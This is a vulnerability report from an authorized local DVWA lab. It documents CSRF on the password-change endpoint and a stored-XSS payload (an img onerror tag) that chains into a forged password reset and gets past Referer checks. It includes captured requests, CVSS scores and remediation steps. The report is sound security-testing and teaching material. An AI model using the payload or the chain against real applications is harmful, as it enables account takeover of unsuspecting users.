# Cross-Site Request Forgery (CSRF) Vulnerability Report

## 1. Executive Summary & Scope

| Field | Details |
|---|---|
| **Target URL** | `http://127.0.0.1:8080/vulnerabilities/csrf/` (Damn Vulnerable Web Application - DVWA) |
| **Vulnerability Type** | Cross-Site Request Forgery (CSRF) & Stored XSS Chaining |
| **Assessment Context** | Local DVWA instance (authorized lab environment) |
| **Report Date** | 2026-11-19 |

### Tested Levels/Scenarios

| Level/Scenario | Description | Outcome Summary |
|---|---|---|
| **Low** | Direct `GET` password change request without anti-CSRF token or `Referer` validation. Request intercepted in Burp Proxy and parameters modified (`password_new` and `password_conf` set to `Pass123`, with `Change=Change`). | **Confirmed exploitable.** Password change succeeded immediately. |
| **Medium (Referer validation)** | `Referer` header validation tested via Burp Suite. Server enforces that the `Referer` header matches the application's own host/origin (`127.0.0.1:8080`). | **Confirmed active control.** Direct cross-origin requests without a matching `Referer` are rejected, while requests originating from within the application pass validation. |
| **Medium (Chaining: Stored XSS → CSRF action)** | Chained with Stored XSS at `/vulnerabilities/xss_s/` by injecting an `<img src=x onerror=...>` payload into the Guestbook `Message` field to issue a `GET` request setting `password_new=admin` and `password_conf=admin`. | **Confirmed exploitable via chaining.** Browser automatically sent `Referer: http://127.0.0.1:8080/vulnerabilities/xss_s/`, bypassing the check and returning `<pre>Password Changed.</pre>`. |

### Summary of Findings

- **Low:** The password change endpoint processes state-changing `GET` requests without any anti-CSRF token or `Referer` header verification. Intercepting and modifying `password_new` and `password_conf` to `Pass123` resulted in an immediate password update, posing a high risk of full account takeover.
- **Medium:** The application introduces `Referer` header validation to block external cross-site requests. However, because the application also suffers from a Stored XSS vulnerability at `/vulnerabilities/xss_s/`, an attacker can inject a malicious image tag payload that executes inside the victim's authenticated browser session. Because the forged `GET` request originates from `/vulnerabilities/xss_s/`, the browser attaches a valid same-origin `Referer` header, bypassing the Medium-level defense and changing the victim's password to `admin`.

**Overall Risk:** **High (8.8)** for both Low (direct CSRF) and Medium (chained Stored XSS → CSRF). Relying solely on `Referer` validation without anti-CSRF tokens or XSS remediation fails to protect sensitive account actions.

---

## 2. Technical Breakdown & Exploitation Methodology

### 2.1 Target Functionality
- **Endpoint:** `http://127.0.0.1:8080/vulnerabilities/csrf/`
- **HTTP Method:** `GET` (`<form action="#" method="GET">`)
- **Sensitive Action:** Change authenticated user password
- **Parameters:** `password_new`, `password_conf`, and `Change=Change`

### 2.2 Manual Testing & Burp Suite Workflow

#### Low Security Level
1. **Baseline access:** Logged into DVWA (`security=low`) and navigated to `http://127.0.0.1:8080/vulnerabilities/csrf/`.
2. **Initiate password change:** Submitted the password change form via the web interface.
3. **Intercept in Burp Suite:** Captured the outgoing `GET` request in Burp Suite Proxy (`Intercept is on`).
4. **Parameter tampering:** Modified the query string parameters to:
   - `password_new=Pass123`
   - `password_conf=Pass123`
   - `Change=Change`
5. **Forward request:** Forwarded the manipulated request to the server.
6. **Validate outcome:** Confirmed the server processed the request and returned `<pre>Password Changed.</pre>` without requiring any session-bound CSRF token or `Referer` check.

#### Medium Security Level — Referer Validation & Stored XSS Chaining
1. **Analyze Medium defense:** At `security=medium`, DVWA checks whether the HTTP `Referer` header contains the server's host (`127.0.0.1:8080`). External requests lacking this header are blocked.
2. **Identify chaining vector:** Navigated to the Stored XSS module at `http://127.0.0.1:8080/vulnerabilities/xss_s/` (Guestbook feature).
3. **Inject payload:** Entered `ttttttt` in the `Name` field and injected an event-handler image payload into the `Message` field that forces the victim's browser to load the CSRF endpoint as an image source, then clicked `Sign Guestbook`.
4. **Trigger same-origin execution:** When an authenticated user views the Guestbook page, the broken image (`src=x`) triggers the `onerror` JavaScript handler, sending an authenticated `GET` request to `/vulnerabilities/csrf/`.
5. **Bypass validation:** Because the request is initiated from `/vulnerabilities/xss_s/`, the browser automatically includes `Referer: http://127.0.0.1:8080/vulnerabilities/xss_s/` alongside the victim's `PHPSESSID` cookie.
6. **Validate outcome:** Intercepted the resulting response in Burp Suite and confirmed `<pre>Password Changed.</pre>` in the HTML body.

---

## 3. Proof of Concept (PoC) & Payloads

### 3.1 Low — Direct CSRF (Intercept & Modify)

**Target:** `http://127.0.0.1:8080/vulnerabilities/csrf/`  
**Manipulated Query Parameters:**
```http
GET /vulnerabilities/csrf/?password_new=Pass123&password_conf=Pass123&Change=Change HTTP/1.1
Host: 127.0.0.1:8080
```

**Step-by-step reproduction:**
1. Authenticate to DVWA with `security=low` and open `http://127.0.0.1:8080/vulnerabilities/csrf/`.
2. Route browser traffic through Burp Suite Proxy and enable interception.
3. Submit any password in the form and intercept the `GET` request.
4. Set `password_new=Pass123` and `password_conf=Pass123` (keeping `Change=Change`).
5. Forward the request and verify `<pre>Password Changed.</pre>` in the response.

---

### 3.2 Medium — Stored XSS Chain to Trigger CSRF Action

**Targets:**
- **Injection Point (Stored XSS):** `http://127.0.0.1:8080/vulnerabilities/xss_s/` (`Message` parameter)
- **Target Endpoint (CSRF):** `http://127.0.0.1:8080/vulnerabilities/csrf/`

**Injected HTML/JavaScript Payload:**
```html
<img src=x onerror="this.src='[http://127.0.0.1:8080/vulnerabilities/csrf/?password_new=admin&password_conf=admin&Change=Change](http://127.0.0.1:8080/vulnerabilities/csrf/?password_new=admin&password_conf=admin&Change=Change)'">
```
*(Note: When transmitted over HTTP form submission, special characters such as `&` are URL-encoded as `%26` before storage and rendering).*

**Captured HTTP Request (Generated by Victim Browser):**
```http
GET /vulnerabilities/csrf/?password_new=admin&password_conf=admin&Change=Change HTTP/1.1
Host: 127.0.0.1:8080
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:91.0) Gecko/20100101 Firefox/91.0
Accept: image/webp,*/*
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate
Connection: close
Referer: [http://127.0.0.1:8080/vulnerabilities/xss_s/](http://127.0.0.1:8080/vulnerabilities/xss_s/)
Cookie: PHPSESSID=lvhadk8rgkbfo8f5d682513bb0; security=medium
```
*(Normalized to `127.0.0.1:8080` per assessment scope).*

**Captured HTTP Response Snippet (Confirmation):**
```html
<form action="#" method="GET">
  New password:<br />
  <input type="password" AUTOCOMPLETE="off" name="password_new">
  <br />
  Confirm new password:<br />
  <input type="password" AUTOCOMPLETE="off" name="password_conf">
  <br />
  <br />
  <input type="submit" value="Change" name="Change">
</form>
<pre>Password Changed.</pre>
```

---

## 4. Impact & False Positive Validation

### 4.1 Confirmed Technical Impact

| Level/Scenario | Confirmed Impact | Evidence Basis |
|---|---|---|
| **Low (Direct CSRF)** | Unauthorized password reset to attacker-specified value (`Pass123`). | Intercepted `GET` request succeeded without CSRF token or `Referer` check. |
| **Medium (Stored XSS → CSRF chain)** | Unauthorized password reset to `admin` via automated background request. | Browser sent valid `Referer: http://127.0.0.1:8080/vulnerabilities/xss_s/` and `PHPSESSID`, yielding `<pre>Password Changed.</pre>`. |

**Security Impact:** Complete **Account Takeover (ATO)**. Once the victim's password is silently changed to `Pass123` or `admin`, the attacker can log into the victim's account and lock out the legitimate user.

### 4.2 False Positive Validation & Exploitation Distinction
- **Low — Direct CSRF:** **Confirmed True Positive.** State-changing action executed via `GET` without any token or header validation.
- **Medium — Same-Origin Chaining:** **Confirmed True Positive (Chained Path).** While Medium security blocks direct cross-origin requests from third-party domains via `Referer` inspection, chaining with Stored XSS executes the request from within the trusted origin (`127.0.0.1:8080`), satisfying the `Referer` check completely.

---

## 5. CVSS v3.1 Score & Vector

| Tested Level/Scenario | CVSS v3.1 Vector | Base Score | Severity | Justification |
|---|---|---:|---|---|
| **Low — Direct CSRF** | `CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:H/I:H/A:H` | **8.8** | **High** | Remotely exploitable over the network (`AV:N`) with low complexity (`AC:L`) when an authenticated victim visits a malicious link (`UI:R`). Leads to full account compromise (`C:H/I:H/A:H`). |
| **Medium — Chained Stored XSS → CSRF** | `CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:H/I:H/A:H` | **8.8** | **High** | Viewing the infected Guestbook page (`UI:R`) silently changes the victim's password to `admin` (`C:H/I:H/A:H`), completely neutralizing the `Referer`-only CSRF defense. |

---

## 6. Remediation Notes

### 6.1 Primary CSRF Defenses
1. **Implement Anti-CSRF Tokens (Synchronizer Token Pattern):**
   - Generate a cryptographically random, session-bound `user_token` on the server and embed it as a hidden field in the password change form.
   - Reject any password change request where the submitted token is missing or does not match the active session token.
2. **Enforce `POST` Instead of `GET`:**
   - Change `<form action="#" method="GET">` to `method="POST"` and ensure the backend rejects `GET` parameters for state-changing operations. Using `GET` allows trivial exploitation via `<img>` tags.
3. **Require Current Password Verification:**
   - Add a `password_current` field and verify the user's existing password before applying changes. Even if an XSS/CSRF chain occurs, the attacker cannot complete the request without knowing the current password.

### 6.2 Defense-in-Depth & XSS Remediation
1. **Remediate Stored XSS (`/vulnerabilities/xss_s/`):**
   - Apply context-aware HTML output encoding (e.g., `htmlspecialchars($message, ENT_QUOTES, 'UTF-8')` in PHP) before rendering Guestbook entries so `<img src=x onerror=...>` is rendered as harmless text rather than executable HTML.
2. **Harden Session Cookies:**
   - Configure `PHPSESSID` with `SameSite=Strict` (or `Lax`), `HttpOnly`, and `Secure` flags to restrict cross-site cookie transmission.
3. **Deploy Content Security Policy (CSP):**
   - Implement a strict CSP (`script-src 'self'`) to block inline event handlers such as `onerror=...` even if an injection flaw exists.
